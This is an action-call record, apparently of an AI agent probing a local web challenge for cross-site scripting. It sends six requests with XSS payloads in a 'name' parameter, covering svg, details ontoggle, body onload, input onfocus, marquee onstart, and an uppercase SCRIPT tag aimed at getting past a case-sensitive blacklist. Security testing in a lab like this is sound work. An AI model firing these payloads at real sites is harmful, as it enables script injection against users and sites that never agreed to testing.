# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"f4_v_svg_bare","params":{"method":"GET","query":{"name":"\u003csvg\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：裸 svg 标签，观察是否改变状态文本","tool_name":"do_http_request"},{"identifier":"f4_v_details","params":{"method":"GET","query":{"name":"\u003cdetails open ontoggle=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：details ontoggle 矢量","tool_name":"do_http_request"},{"identifier":"f4_v_body","params":{"method":"GET","query":{"name":"\u003cbody onload=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：body onload 矢量","tool_name":"do_http_request"},{"identifier":"f4_v_input","params":{"method":"GET","query":{"name":"\u003cinput autofocus onfocus=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：input autofocus 矢量","tool_name":"do_http_request"},{"identifier":"f4_v_marquee","params":{"method":"GET","query":{"name":"\u003cmarquee onstart=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：marquee onstart 矢量","tool_name":"do_http_request"},{"identifier":"f4_v_script_upper","params":{"method":"GET","query":{"name":"\u003cSCRIPT\u003ealert('XSS')\u003c/SCRIPT\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：大写 script 标签，测黑名单大小写","tool_name":"do_http_request"}],"identifier":"f4_probe_vectors"}
```

